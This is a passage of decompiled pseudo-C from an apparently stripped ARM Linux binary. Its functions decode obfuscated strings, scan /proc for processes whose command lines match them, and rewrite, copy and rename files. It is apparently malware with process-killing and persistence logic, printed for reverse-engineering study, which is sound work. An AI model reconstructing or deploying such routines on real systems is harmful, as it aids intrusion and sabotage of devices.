        bVar4 = *(byte *)(iVar1 + 1);
        iVar2 = 4;
        pbVar3 = (byte *)(iVar1 + 1);
        do {
          while ((bVar4 & 0xdf) != 0) {
            pbVar3 = pbVar3 + 1;
            bVar4 = *pbVar3;
          }
          while (bVar4 == 0x20) {
            pbVar3 = pbVar3 + 1;
            bVar4 = *pbVar3;
          }
          iVar2 = iVar2 + -1;
        } while (iVar2 != 0);
        if (bVar4 != 0) {
          iVar1 = FUN_0004a484();
          if (iVar1 != 0) {
            iVar1 = 1;
          }
          return iVar1;
        }
      }
    }
  }
  return 1;
}

// ---------------------------------------------------------
// Function: FUN_00020a7c @ 00020a7c
// ---------------------------------------------------------

void FUN_00020a7c(undefined4 param_1)

{
  undefined4 uVar1;
  int iVar2;
  undefined1 *puVar3;
  char *pcVar4;
  char local_2018 [4096];
  undefined1 uStack_1018;
  char local_1017 [4095];
  
  iVar2 = FUN_0004b000();
  if (iVar2 + 1U < 0x1001) {
    FUN_0004a5cc(local_2018,param_1);
    puVar3 = (undefined1 *)FUN_0004b150(local_2018,0x2f);
    if ((puVar3 != (undefined1 *)0x0 && puVar3 != local_2018) && (*puVar3 = 0, local_2018[0] == '/')
       ) {
      FUN_0004af18(&uStack_1018,local_2018);
      uVar1 = DAT_00020b54;
      pcVar4 = local_1017;
      while (local_1017[0] != '\0') {
        while (local_1017[0] != '/') {
          pcVar4 = pcVar4 + 1;
          local_1017[0] = *pcVar4;
          if (local_1017[0] == '\0') goto LAB_00020b20;
        }
        *pcVar4 = '\0';
        FUN_00049858(&uStack_1018,uVar1);
        *pcVar4 = '/';
        pcVar4 = pcVar4 + 1;
        local_1017[0] = *pcVar4;
      }
LAB_00020b20:
      FUN_00049858(&uStack_1018,DAT_00020b54);
    }
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_00020b58 @ 00020b58
// ---------------------------------------------------------

void FUN_00020b58(int param_1)

{
  int iVar1;
  int iVar2;
  
  if (param_1 < 2) {
    return;
  }
  iVar1 = FUN_0004d8b4();
  if (iVar1 == param_1) {
    return;
  }
  iVar1 = FUN_00020998(param_1);
  if (iVar1 != 0) {
    return;
  }
  if (0 < *(int *)(DAT_00020c0c + 0x20b90)) {
    iVar1 = 0;
    do {
      iVar2 = iVar1 * 0x10;
      iVar1 = iVar1 + 1;
      if (param_1 == *(int *)(DAT_00020c10 + 0x20ba0 + iVar2)) {
        return;
      }
    } while (iVar1 != *(int *)(DAT_00020c0c + 0x20b90));
    if (0x7f < iVar1) {
      return;
    }
  }
  iVar1 = FUN_00044084(0x10,param_1,0);
  if (iVar1 != 0) {
    return;
  }
  iVar1 = *(int *)(DAT_00020c14 + 0x20be4);
  *(int *)(DAT_00020c14 + 0x20be4) = iVar1 + 1;
  iVar2 = DAT_00020c18 + 0x20bf8 + iVar1 * 0x10;
  *(int *)(DAT_00020c18 + 0x20bf8 + iVar1 * 0x10) = param_1;
  *(undefined4 *)(iVar2 + 4) = 0;
  *(undefined4 *)(iVar2 + 8) = 0;
  *(undefined4 *)(iVar2 + 0xc) = 0;
  return;
}

// ---------------------------------------------------------
// Function: FUN_00020c1c @ 00020c1c
// ---------------------------------------------------------

undefined4 FUN_00020c1c(undefined4 param_1,int param_2)

{
  char cVar1;
  int iVar2;
  int iVar3;
  char *pcVar4;
  undefined1 auStack_50 [64];
  char *pcVar5;
  
  FUN_0004a214(auStack_50,0x40,*(undefined4 *)(DAT_00020ce4 + 0x20c54),param_1);
  iVar2 = FUN_00043e78(auStack_50,0);
  if (-1 < iVar2) {
    iVar3 = FUN_0004d998(iVar2,param_2,0x3f);
    FUN_0004d814(iVar2);
    if (0 < iVar3) {
      *(undefined1 *)(param_2 + iVar3) = 0;
      iVar2 = FUN_0004b000(param_2);
      if (iVar2 != 0) {
        pcVar5 = (char *)(param_2 + iVar2 + -1);
        do {
          pcVar4 = pcVar5 + -1;
          cVar1 = *pcVar5;
          if (cVar1 != ' ' && (cVar1 != '\r' && cVar1 != '\n')) {
            return 0;
          }
          *pcVar5 = '\0';
          pcVar5 = pcVar4;
        } while (pcVar4 + (1 - param_2) != (char *)0x0);
      }
      return 0;
    }
  }
  return 0xffffffff;
}

// ---------------------------------------------------------
// Function: FUN_00020ce8 @ 00020ce8
// ---------------------------------------------------------

void FUN_00020ce8(int param_1,undefined4 param_2)

{
  int iVar1;
  int iVar2;
  
  switch(param_1) {
  case 1:
    break;
  case 2:
    break;
  case 3:
    break;
  case 4:
    break;
  case 5:
    goto LAB_00020d70;
  case 6:
    goto LAB_00020d70;
  case 7:
    goto LAB_00020d70;
  case 8:
LAB_00020d70:
    iVar1 = *(int *)(DAT_00020dd0 + 0x20d98);
    iVar2 = DAT_00020dd4 + 0x20d88;
    goto LAB_00020d54;
  case 9:
    break;
  case 10:
    break;
  case 0xb:
    break;
  case 0xc:
    iVar2 = DAT_00020dd8 + 0x20d98;
    iVar1 = DAT_00020ddc + 0x20d9c;
    goto LAB_00020d54;
  case 0xd:
    iVar2 = DAT_00020de0 + 0x20dac;
    iVar1 = DAT_00020de4 + 0x20db0;
    goto LAB_00020d54;
  default:
    iVar2 = DAT_00020de8 + 0x20dc0;
    iVar1 = (int)&DAT_00020dc4 + DAT_00020dec;
    goto LAB_00020d54;
  }
  iVar2 = DAT_00020dc8 + 0x20d54;
  iVar1 = DAT_00020dcc + 0x20d58;
LAB_00020d54:
  FUN_0004a214(param_2,0x1000,iVar1,*(undefined4 *)(DAT_00020dc4 + 0x20cf8 + param_1 * 4),
               iVar2 + 0x2004);
  return;
}

// ---------------------------------------------------------
// Function: FUN_00020df0 @ 00020df0
// ---------------------------------------------------------

void FUN_00020df0(undefined4 param_1)

{
  char cVar1;
  bool bVar2;
  undefined1 *puVar3;
  int iVar4;
  int iVar5;
  int iVar6;
  int *piVar7;
  uint uVar8;
  int iVar9;
  uint uVar10;
  int iVar11;
  uint uVar12;
  undefined1 *puVar13;
  char *pcVar14;
  char cVar15;
  char *pcVar16;
  undefined8 uVar17;
  uint local_dc;
  undefined1 auStack_c8 [16];
  uint local_b8;
  int local_98;
  int local_94;
  
  uVar17 = FUN_0004986c(param_1,auStack_c8);
  if (((int)uVar17 != 0) || ((local_b8 & 0xf000) != 0x8000)) {
    return;
  }
  uVar8 = local_98 - 1;
  uVar10 = local_94 - (uint)(local_98 == 0);
  if (uVar10 != 0 || uVar10 < (0x3ffff < uVar8)) {
    return;
  }
  iVar11 = local_98 + 1;
  puVar3 = (undefined1 *)
           thunk_FUN_000459e4(iVar11,(int)((ulonglong)uVar17 >> 0x20),uVar8,
                              uVar10 - (0x3ffff >= uVar8));
  iVar11 = thunk_FUN_000459e4(iVar11);
  if ((iVar11 != 0 && puVar3 != (undefined1 *)0x0) && (iVar4 = FUN_00043e78(param_1,0), -1 < iVar4))
  {
    if (local_98 < 1) {
      FUN_0004d814();
    }
    else {
      uVar8 = 0;
      puVar13 = puVar3;
      do {
        iVar5 = FUN_0004d998(iVar4,puVar13,local_98 - uVar8);
        if (iVar5 < 0) {
          piVar7 = (int *)FUN_00043ca4();
          if (*piVar7 != 4) {
            FUN_0004d814(iVar4);
            thunk_FUN_00044ac8(puVar3);
            goto LAB_00020fb4;
          }
        }
        else {
          if (iVar5 == 0) break;
          uVar8 = uVar8 + iVar5;
          puVar13 = puVar3 + uVar8;
        }
      } while ((int)uVar8 < local_98);
      FUN_0004d814(iVar4);
      *puVar13 = 0;
      iVar5 = DAT_000210ec;
      iVar4 = DAT_000210e8;
      if (uVar8 != 0) {
        iVar9 = DAT_000210e8 + 0x21ef8;
        local_dc = 0;
        bVar2 = false;
        uVar10 = 0;
        do {
          pcVar16 = puVar3 + uVar10;
          pcVar14 = pcVar16;
          uVar12 = uVar10;
          do {
            if (*pcVar14 == '\n') {
              if (uVar12 < uVar8) {
                uVar12 = uVar12 + 1;
              }
              cVar15 = '\n';
              goto LAB_00020f50;
            }
            uVar12 = uVar12 + 1;
            pcVar14 = pcVar14 + 1;
          } while (uVar12 < uVar8);
          cVar15 = puVar3[uVar12];
          pcVar14 = puVar3 + uVar12;
LAB_00020f50:
          cVar1 = *(char *)(iVar5 + 0x20f08);
          *pcVar14 = '\0';
          if (((cVar1 == '\0') || (iVar6 = FUN_0004b5cc(pcVar16,iVar5 + 0x20f08), iVar6 == 0)) &&
             ((*(char *)(iVar4 + 0x21ef8) == '\0' ||
              (iVar6 = FUN_0004b5cc(pcVar16,iVar9), iVar6 == 0)))) {
            iVar6 = iVar11 + local_dc;
            *pcVar14 = cVar15;
            local_dc = local_dc + (uVar12 - uVar10);
            FUN_0004a5cc(iVar6,pcVar16);
          }
          else {
            *pcVar14 = cVar15;
            bVar2 = true;
          }
          uVar10 = uVar12;
        } while (uVar12 < uVar8);
        thunk_FUN_00044ac8(puVar3);
        if ((bVar2) && (iVar4 = FUN_00043e78(param_1,DAT_000210f0), -1 < iVar4)) {
          if (local_dc != 0) {
            uVar8 = 0;
            do {
              iVar5 = FUN_0004db68(iVar4,iVar11 + uVar8,local_dc - uVar8);
              if (iVar5 < 0) {
                piVar7 = (int *)FUN_00043ca4();
                if (*piVar7 != 4) break;
              }
              else {
                uVar8 = uVar8 + iVar5;
                if (iVar5 == 0) break;
              }
            } while (uVar8 < local_dc);
          }
          thunk_FUN_00044ac8(iVar11);
          FUN_000493d0(iVar4,local_b8 & 0xfff);
          FUN_0004d874(iVar4);
          FUN_0004d814(iVar4);
          return;
        }
        goto LAB_00020fb4;
      }
    }
  }
  thunk_FUN_00044ac8(puVar3);
LAB_00020fb4:
  thunk_FUN_00044ac8(iVar11);
  return;
}

// ---------------------------------------------------------
// Function: FUN_000213ac @ 000213ac
// ---------------------------------------------------------

undefined4 FUN_000213ac(undefined4 param_1,undefined4 param_2)

{
  undefined4 uVar1;
  int iVar2;
  int iVar3;
  undefined1 *puVar4;
  int iVar5;
  int *piVar6;
  undefined4 uVar7;
  uint uVar8;
  uint uVar9;
  bool bVar10;
  uint local_3118;
  uint local_3114;
  uint local_3110;
  uint local_310c;
  uint local_3100;
  int local_30fc;
  undefined1 auStack_30b8 [48];
  uint local_3088;
  int local_3084;
  undefined1 auStack_3020 [4096];
  undefined1 auStack_2020 [8192];
  
  uVar7 = *(undefined4 *)(DAT_000215e4 + 0x213c0);
  uVar1 = FUN_0004d8b4();
  iVar2 = FUN_0004a214(auStack_3020,0x1000,uVar7,param_2,uVar1);
  if (DAT_000215e8 < iVar2 - 1U) {
    return 0xffffffff;
  }
  iVar2 = FUN_00043e78(param_1,0);
  if (iVar2 < 0) {
    return 0xffffffff;
  }
  iVar3 = FUN_00049448(iVar2,auStack_30b8);
  if ((iVar3 == 0) && ((int)(uint)(local_3088 == 0) <= local_3084)) {
    FUN_0004af18(auStack_2020,auStack_3020);
    puVar4 = (undefined1 *)FUN_0004b150(auStack_2020,0x2f);
    if ((puVar4 != (undefined1 *)0x0) && (puVar4 != auStack_2020)) {
      *puVar4 = 0;
      iVar3 = FUN_000498c4(auStack_2020,&local_3118);
      if (iVar3 == 0) {
        if ((local_3114 == 0) && (local_3114 = local_3118, local_3118 == 0)) {
          local_3114 = 0x200;
        }
        local_3110 = local_3110 | local_310c;
        if (local_3110 != 0) {
          uVar9 = local_3084 + (uint)(0xfffeffff < local_3088);
          uVar8 = local_3114 * local_30fc +
                  (int)((ulonglong)local_3114 * (ulonglong)local_3100 >> 0x20);
          bVar10 = local_3088 + 0x10000 <= (uint)((ulonglong)local_3114 * (ulonglong)local_3100);
          local_3110 = uVar8 - (uVar9 + !bVar10);
          if (uVar8 <= uVar9 && (uint)bVar10 <= uVar8 - uVar9) goto LAB_000215d4;
        }
        iVar3 = FUN_00043e78(auStack_3020,DAT_000215f0,DAT_000215ec,local_3110);
        if (-1 < iVar3) {
          do {
            while( true ) {
              uVar8 = FUN_0004d998(iVar2,auStack_2020,0x2000);
              if (-1 < (int)uVar8) break;
              piVar6 = (int *)FUN_00043ca4();
              if (*piVar6 != 4) {
LAB_0002154c:
                FUN_0004d814(iVar2);
                FUN_0004d814(iVar3);
LAB_0002155c:
                FUN_0004db00(auStack_3020);
                return 0xffffffff;
              }
            }
            if (uVar8 == 0) {
              FUN_0004d814(iVar2);
              FUN_000493d0(iVar3,DAT_000215ec);
              FUN_0004d874(iVar3);
              iVar2 = FUN_0004d814(iVar3);
              if ((iVar2 == 0) && (iVar2 = FUN_0004a200(auStack_3020,param_2), iVar2 == 0)) {
                return 0;
              }
              goto LAB_0002155c;
            }
            uVar9 = 0;
            do {
              iVar5 = FUN_0004db68(iVar3,auStack_2020 + uVar9,uVar8 - uVar9);
              if (iVar5 < 0) {
                piVar6 = (int *)FUN_00043ca4();
                if (*piVar6 != 4) goto LAB_0002154c;
              }
              else {
                uVar9 = uVar9 + iVar5;
                if (iVar5 == 0) goto LAB_0002154c;
              }
            } while (uVar9 < uVar8);
          } while( true );
        }
      }
    }
  }
LAB_000215d4:
  FUN_0004d814(iVar2);
  return 0xffffffff;
}

// ---------------------------------------------------------
// Function: FUN_000215f4 @ 000215f4
// ---------------------------------------------------------

bool FUN_000215f4(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  bool bVar1;
  int iVar2;
  int local_140;
  int local_13c;
  int local_e0;
  int local_dc;
  int local_a8;
  int local_a4;
  int local_48;
  int local_44;
  
  iVar2 = FUN_0004a214(param_4,0x1000,*(undefined4 *)(DAT_000216cc + 0x2160c),param_1,param_2);
  if (DAT_000216d0 < iVar2 - 1U) {
    bVar1 = false;
  }
  else {
    iVar2 = FUN_0004986c(param_3,&local_140);
    if ((((iVar2 != 0) || (iVar2 = FUN_0004986c(param_4,&local_a8), iVar2 != 0)) ||
        (local_13c != local_a4 || local_140 != local_a8)) ||
       (local_dc != local_44 || local_e0 != local_48)) {
      iVar2 = FUN_000213ac(param_3,param_4);
      return iVar2 == 0;
    }
    bVar1 = true;
  }
  return bVar1;
}

// ---------------------------------------------------------
// Function: FUN_000216d4 @ 000216d4
// ---------------------------------------------------------

/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

bool FUN_000216d4(undefined4 param_1)

{
  int iVar1;
  char local_2068 [4];
  char acStack_2064 [4];
  char local_2060 [4];
  undefined2 local_205c;
  undefined1 local_205a;
  undefined1 auStack_2058 [64];
  undefined1 auStack_2018 [4096];
  undefined1 auStack_1018 [4100];
  
  local_2068 = (char  [4])s__proc_self_exe_0002179c._0_4_;
  acStack_2064 = (char  [4])s__proc_self_exe_0002179c._4_4_;
  local_2060 = (char  [4])s__proc_self_exe_0002179c._8_4_;
  local_205c = (undefined2)ram0x000217a8;
  local_205a = 0;
  iVar1 = FUN_0004d9cc(local_2068,auStack_2018,DAT_000217ac);
  if (0 < iVar1) {
    auStack_2018[iVar1] = 0;
    FUN_0004a214(auStack_2058,0x40,*(undefined4 *)(DAT_000217b0 + 0x21760),param_1);
    iVar1 = FUN_0004d9cc(auStack_2058,auStack_1018,DAT_000217ac);
    if (0 < iVar1) {
      auStack_1018[iVar1] = 0;
      iVar1 = FUN_0004aee4(auStack_2018);
      return iVar1 == 0;
    }
  }
  return false;
}

// ---------------------------------------------------------
// Function: FUN_000217b4 @ 000217b4
// ---------------------------------------------------------

void FUN_000217b4(undefined4 param_1)

{
  int iVar1;
  undefined4 uVar2;
  int iVar3;
  int *piVar4;
  undefined4 uVar5;
  uint uVar6;
  uint uVar7;
  int iVar8;
  undefined1 auStack_20b8 [152];
  undefined1 auStack_2020 [4096];
  undefined1 auStack_1020 [4100];
  
  iVar1 = FUN_0004a214(auStack_1020,0x1000,*(undefined4 *)(DAT_00021a0c + 0x21808),param_1);
  if (iVar1 - 1U <= DAT_00021a10) {
    iVar1 = FUN_0004986c(param_1);
    if ((iVar1 == 0) && (iVar1 = FUN_0004986c(auStack_1020,auStack_20b8), iVar1 != 0)) {
      FUN_000213ac(param_1,auStack_1020);
    }
  }
  iVar1 = DAT_00021a14;
  FUN_00020a7c(param_1);
  uVar5 = *(undefined4 *)(iVar1 + 0x2180c);
  uVar2 = FUN_0004d8b4();
  iVar3 = FUN_0004a214(auStack_2020,0x1000,uVar5,param_1,uVar2);
  if ((iVar3 - 1U <= DAT_00021a10) &&
     (iVar3 = FUN_00043e78(auStack_2020,DAT_00021a1c,DAT_00021a18), -1 < iVar3)) {
    iVar8 = *(int *)(iVar1 + 0x21824);
    iVar1 = FUN_0004adec(iVar8,10);
    if (iVar1 == 0) {
      uVar7 = FUN_0004b000(iVar8);
    }
    else {
      uVar7 = (iVar1 - iVar8) + 1;
    }
    if (uVar7 != 0) {
      uVar6 = 0;
      do {
        iVar1 = FUN_0004db68(iVar3,iVar8 + uVar6,uVar7 - uVar6);
        if (iVar1 < 0) {
          piVar4 = (int *)FUN_00043ca4();
          if (*piVar4 != 4) goto LAB_000218c0;
        }
        else {
          uVar6 = uVar6 + iVar1;
          if (iVar1 == 0) goto LAB_000218c0;
        }
      } while (uVar6 < uVar7);
    }
    iVar1 = DAT_00021a20 + 0x249ac;
    uVar7 = FUN_0004b000(iVar1);
    if (uVar7 != 0) {
      uVar6 = 0;
      do {
        while( true ) {
          iVar8 = FUN_0004db68(iVar3,iVar1 + uVar6,uVar7 - uVar6);
          if (-1 < iVar8) break;
          piVar4 = (int *)FUN_00043ca4();
          if (*piVar4 != 4) goto LAB_000218c0;
          if (uVar7 <= uVar6) goto LAB_00021944;
        }
        uVar6 = uVar6 + iVar8;
        if (iVar8 == 0) goto LAB_000218c0;
      } while (uVar6 < uVar7);
    }
LAB_00021944:
    iVar1 = DAT_00021a24 + 0x21950;
    do {
      iVar8 = FUN_0004db68(iVar3,iVar1,1);
      if (-1 < iVar8) {
        if (iVar8 != 0) {
          FUN_000493d0(iVar3,DAT_00021a18);
          FUN_0004d874(iVar3);
          iVar1 = FUN_0004d814(iVar3);
          if ((iVar1 == 0) && (iVar1 = FUN_0004a200(auStack_2020,param_1), iVar1 == 0)) {
            return;
          }
          FUN_0004db00(auStack_2020);
          return;
        }
        break;
      }
      piVar4 = (int *)FUN_00043ca4();
    } while (*piVar4 == 4);
LAB_000218c0:
    FUN_0004d814(iVar3);
    FUN_0004db00(auStack_2020);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_00021a28 @ 00021a28
// ---------------------------------------------------------

void FUN_00021a28(undefined4 param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  int *piVar4;
  int iVar5;
  int iVar6;
  int iVar7;
  undefined1 *puVar8;
  undefined1 auStack_1028 [4100];
  
  iVar1 = FUN_0004a214(auStack_1028,0x1000,*(undefined4 *)(DAT_00021b70 + 0x21a64),param_1,
                       DAT_00021b6c + 0x23a3c);
  if (DAT_00021b74 < iVar1 - 1U) {
    return;
  }
  iVar2 = FUN_00043e78(auStack_1028,0);
  iVar1 = DAT_00021b80;
  if (-1 < iVar2) {
    iVar7 = DAT_00021b78 + 0x21aac;
    iVar5 = 0;
    iVar6 = DAT_00021b7c;
LAB_00021aac:
    do {
      puVar8 = (undefined1 *)(iVar5 + iVar7);
      iVar3 = FUN_0004d998(iVar2,puVar8,iVar6);
      if (-1 < iVar3) {
        if (iVar3 == 0) {
          FUN_0004d814(iVar2);
          *puVar8 = 0;
          if (iVar5 < 1) goto LAB_00021b00;
        }
        else {
          iVar5 = iVar5 + iVar3;
          if (iVar5 <= iVar1) {
            iVar6 = 0x3fff - iVar5;
            goto LAB_00021aac;
          }
          FUN_0004d814(iVar2);
          *(undefined1 *)(iVar5 + iVar7) = 0;
        }
        iVar1 = FUN_0004b5cc(DAT_00021b88 + 0x21b3c,DAT_00021b84 + 0x24bf8);
        if (iVar1 != 0) {
          return;
        }
        goto LAB_00021b00;
      }
      piVar4 = (int *)FUN_00043ca4();
    } while (*piVar4 == 4);
    FUN_0004d814(iVar2);
  }
LAB_00021b00:
  FUN_000217b4(auStack_1028);
  return;
}

// ---------------------------------------------------------
// Function: FUN_00021b8c @ 00021b8c
// ---------------------------------------------------------

void FUN_00021b8c(char *param_1,int param_2)

{
  int iVar1;
  int iVar2;
  int iVar3;
  int *piVar4;
  int iVar5;
  int iVar6;
  undefined1 *puVar7;
  int iVar8;
  undefined1 auStack_10c8 [152];
  undefined1 auStack_1030 [4108];
  
  if ((param_1 != (char *)0x0) && (*param_1 != '\0')) {
    iVar1 = FUN_0004a214(auStack_1030,DAT_00021d38,*(undefined4 *)(DAT_00021d34 + 0x21c04),param_1);
    if (((DAT_00021d3c < iVar1 - 1U) ||
        ((iVar1 = FUN_0004986c(auStack_1030,auStack_10c8), iVar1 != 0 ||
         (iVar1 = FUN_0004a200(auStack_1030,param_1), iVar1 != 0)))) &&
       (iVar1 = FUN_0004986c(param_1,auStack_10c8), iVar1 == 0)) {
      if ((param_2 != 0) && (iVar2 = FUN_00043e78(param_1,0), iVar1 = DAT_00021d48, -1 < iVar2)) {
        iVar6 = DAT_00021d40 + 0x21c4c;
        iVar5 = 0;
        iVar8 = DAT_00021d44;
LAB_00021c48:
        do {
          puVar7 = (undefined1 *)(iVar5 + iVar6);
          iVar3 = FUN_0004d998(iVar2,puVar7,iVar8);
          if (-1 < iVar3) {
            if (iVar3 == 0) {
              FUN_0004d814(iVar2);
              *puVar7 = 0;
              if (iVar5 < 1) goto LAB_00021ca8;
            }
            else {
              iVar5 = iVar5 + iVar3;
              if (iVar5 <= iVar1) {
                iVar8 = 0x3fff - iVar5;
                goto LAB_00021c48;
              }
              FUN_0004d814(iVar2);
              *(undefined1 *)(iVar5 + iVar6) = 0;
            }
            iVar1 = FUN_0004b5cc(DAT_00021d4c + 0x21ca0,param_2);
            if (iVar1 != 0) {
              FUN_0004db00(param_1);
              return;
            }
            goto LAB_00021ca8;
          }
          piVar4 = (int *)FUN_00043ca4();
        } while (*piVar4 == 4);
        FUN_0004d814(iVar2);
      }
LAB_00021ca8:
      if ((*param_1 != '\0') &&
         (*(char *)(DAT_00021d50 + 0x21cc4) != '\0' || *(char *)(DAT_00021d50 + 0x22cc4) != '\0')) {
        FUN_00020df0(param_1);
      }
    }
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_00021d54 @ 00021d54
// ---------------------------------------------------------

void FUN_00021d54(void)

{
  int iVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  uint uVar6;
  int iVar7;
  int iVar8;
  int iVar9;
  char *pcVar10;
  uint uVar11;
  uint uVar12;
  uint uVar13;
  byte *pbVar14;
  undefined4 local_e0;
  undefined2 local_dc;
  undefined1 auStack_d8 [63];
  char cStack_99;
  char local_98 [108];
  undefined1 local_2c;
  
  local_e0 = DAT_00021f48;
  local_dc = 99;
  iVar7 = FUN_00043918(&local_e0);
  uVar6 = DAT_00021f60;
  iVar5 = DAT_00021f5c;
  iVar4 = DAT_00021f58;
  iVar3 = DAT_00021f54;
  iVar2 = DAT_00021f50;
  iVar1 = DAT_00021f4c;
  if (iVar7 != 0) {
LAB_00021da4:
    iVar8 = FUN_00043960(iVar7);
    if (iVar8 != 0) {
      if ((((*(byte *)(iVar8 + 0x13) - 0x30 < 10) && (iVar8 = FUN_0004a484(iVar8 + 0x13), 1 < iVar8)
           ) && (iVar9 = FUN_0004d8b4(), iVar9 != iVar8)) &&
         (iVar9 = FUN_0004d8c4(), iVar9 != iVar8)) {
        iVar9 = FUN_00020c1c(iVar8,auStack_d8);
        if (iVar9 == 0) {
          pbVar14 = (byte *)(iVar1 + 0x21d8b);
          pcVar10 = &cStack_99;
          uVar11 = DAT_00021f64;
          do {
            uVar12 = iVar2 * (uVar11 + iVar4 + (uVar11 + iVar4 >> 0xd));
            pbVar14 = pbVar14 + 1;
            uVar13 = uVar12 + (uVar12 >> 0x11) & 7;
            uVar12 = iVar2 * (uVar11 + (uVar11 >> 0xd));
            uVar11 = uVar11 + iVar5;
            pcVar10 = pcVar10 + 1;
            *pcVar10 = (*pbVar14 << (8 - uVar13 & 0xff) | *pbVar14 >> uVar13) -
                       ((char)uVar12 + (char)(uVar12 >> 0x11));
          } while (uVar11 != uVar6);
          local_2c = 0;
          if (local_98[0] != '\0') {
            pcVar10 = local_98;
            do {
              iVar9 = FUN_0004aee4(auStack_d8,pcVar10);
              if (iVar9 == 0) {
                iVar9 = FUN_000216d4(iVar8);
                if (iVar9 == 0) {
                  FUN_0004a214(local_98,0x40,*(undefined4 *)(iVar3 + 0x21dcc),iVar8);
                  iVar9 = FUN_00043918(local_98);
                  if (iVar9 == 0) {
                    FUN_00020b58(iVar8);
                  }
                  else {
                    while( true ) {
                      iVar8 = FUN_00043960(iVar9);
                      if (iVar8 == 0) break;
                      if (*(byte *)(iVar8 + 0x13) - 0x30 < 10) {
                        FUN_0004a484(iVar8 + 0x13);
                        FUN_00020b58();
                      }
                    }
                    FUN_000438f4(iVar9);
                  }
                }
                break;
              }
              iVar9 = FUN_0004b000(pcVar10);
              pcVar10 = pcVar10 + iVar9 + 1;
            } while (*pcVar10 != '\0');
          }
        }
      }
      goto LAB_00021da4;
    }
    FUN_000438f4(iVar7);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_00021f68 @ 00021f68
// ---------------------------------------------------------

void FUN_00021f68(void)

{
  int iVar1;
  int iVar2;
  uint uVar3;
  int iVar4;
  int iVar5;
  uint uVar6;
  uint uVar7;
  char *pcVar8;
  char *pcVar9;
  int *piVar10;
  int *piVar11;
  uint uVar12;
  int iVar13;
  byte *pbVar14;
  
  uVar6 = DAT_00022190;
  iVar4 = DAT_0002218c;
  iVar1 = DAT_00022188;
  iVar13 = DAT_00022184;
  uVar3 = DAT_00022180;
  if (*(int *)(DAT_00022174 + 0x21f74) != 0) {
    return;
  }
  pcVar8 = (char *)(DAT_00022178 + 0x21f8b);
  pbVar14 = (byte *)(DAT_0002217c + 0x21f97);
  *(int *)(DAT_00022174 + 0x21f74) = 1;
  pcVar9 = pcVar8;
  do {
    uVar7 = iVar13 * (uVar3 + iVar1 + (uVar3 + iVar1 >> 0xd));
    pbVar14 = pbVar14 + 1;
    uVar7 = uVar7 + (uVar7 >> 0x11) & 7;
    uVar12 = iVar13 * (uVar3 + (uVar3 >> 0xd));
    uVar3 = uVar3 + iVar4;
    pcVar9 = pcVar9 + 1;
    *pcVar9 = (*pbVar14 << (8 - uVar7 & 0xff) | *pbVar14 >> uVar7) -
              ((char)uVar12 + (char)(uVar12 >> 0x11));
  } while (uVar3 != uVar6);
  iVar5 = 0;
  iVar13 = DAT_00022194 + 3;
  *(undefined1 *)((int)&DAT_0002218c + DAT_00022194) = 0;
  uVar3 = DAT_000221a4;
  iVar2 = DAT_0002218c;
  iVar4 = DAT_00022188;
  iVar1 = DAT_00022184;
  do {
    pcVar8 = pcVar8 + 1;
    if (*pcVar8 == '\0') {
      iVar5 = iVar5 + 1;
    }
  } while ((char *)((int)&DAT_00022188 + iVar13) != pcVar8);
  if (iVar5 != 0x16) {
    return;
  }
  pcVar8 = (char *)(DAT_00022198 + 0x22043);
  pbVar14 = (byte *)(DAT_0002219c + 0x22047);
  uVar6 = DAT_000221a0;
  pcVar9 = pcVar8;
  do {
    uVar7 = iVar1 * (uVar6 + iVar4 + (uVar6 + iVar4 >> 0xd));
    pbVar14 = pbVar14 + 1;
    uVar7 = uVar7 + (uVar7 >> 0x11) & 7;
    uVar12 = iVar1 * (uVar6 + (uVar6 >> 0xd));
    uVar6 = uVar6 + iVar2;
    pcVar9 = pcVar9 + 1;
    *pcVar9 = (*pbVar14 << (8 - uVar7 & 0xff) | *pbVar14 >> uVar7) -
              ((char)uVar12 + (char)(uVar12 >> 0x11));
  } while (uVar6 != uVar3);
  iVar1 = DAT_000221a8 + 2;
  *(undefined1 *)((int)&DAT_00022178 + DAT_000221a8 + 3) = 0;
  iVar13 = 0;
  do {
    pcVar8 = pcVar8 + 1;
    if (*pcVar8 == '\0') {
      iVar13 = iVar13 + 1;
    }
  } while (pcVar8 != (char *)((int)&DAT_00022178 + iVar1));
  if (iVar13 != 4) {
    return;
  }
  piVar10 = (int *)(DAT_000221ac + 0x220e8);
  iVar13 = DAT_000221b0 + 0x220f4;
  piVar11 = (int *)(DAT_000221ac + 0x22140);
  do {
    piVar10 = piVar10 + 1;
    *piVar10 = iVar13;
    iVar4 = FUN_0004b000(iVar13);
    iVar1 = DAT_000221b8;
    iVar13 = iVar13 + iVar4 + 1;
  } while (piVar11 != piVar10);
  iVar4 = DAT_000221b4 + 0x22120;
  *(int *)(DAT_000221b8 + 0x22124) = iVar4;
  iVar13 = FUN_0004b000(iVar4);
  iVar4 = iVar4 + iVar13 + 1;
  *(int *)(iVar1 + 0x22128) = iVar4;
  iVar13 = FUN_0004b000(iVar4);
  iVar4 = iVar4 + iVar13 + 1;
  *(int *)(iVar1 + 0x2212c) = iVar4;
  iVar13 = FUN_0004b000(iVar4);
  *(undefined4 *)(DAT_000221bc + 0x22164) = 1;
  *(int *)(iVar1 + 0x22130) = iVar4 + iVar13 + 1;
  return;
}

// ---------------------------------------------------------
// Function: FUN_000221c0 @ 000221c0
// ---------------------------------------------------------

void FUN_000221c0(undefined4 param_1,int param_2)

{
  int iVar1;
  int iVar2;
  int iVar3;
  uint uVar4;
  int *piVar5;
  int extraout_r1;
  uint uVar6;
  int iVar7;
  int iVar8;
  undefined1 *puVar9;
  int iVar10;
  undefined8 uVar11;
  char local_c9;
  undefined1 auStack_c8 [48];
  int local_98;
  int iStack_94;
  
  local_c9 = '\0';
  iVar1 = FUN_0004986c(param_1,auStack_c8);
  if (iVar1 == 0) {
    iVar2 = FUN_00043e78(param_1,0);
    iVar1 = DAT_0002242c;
    if (-1 < iVar2) {
      iVar8 = DAT_00022424 + 0x22218;
      iVar7 = 0;
      iVar10 = DAT_00022428;
LAB_00022214:
      do {
        puVar9 = (undefined1 *)(iVar7 + iVar8);
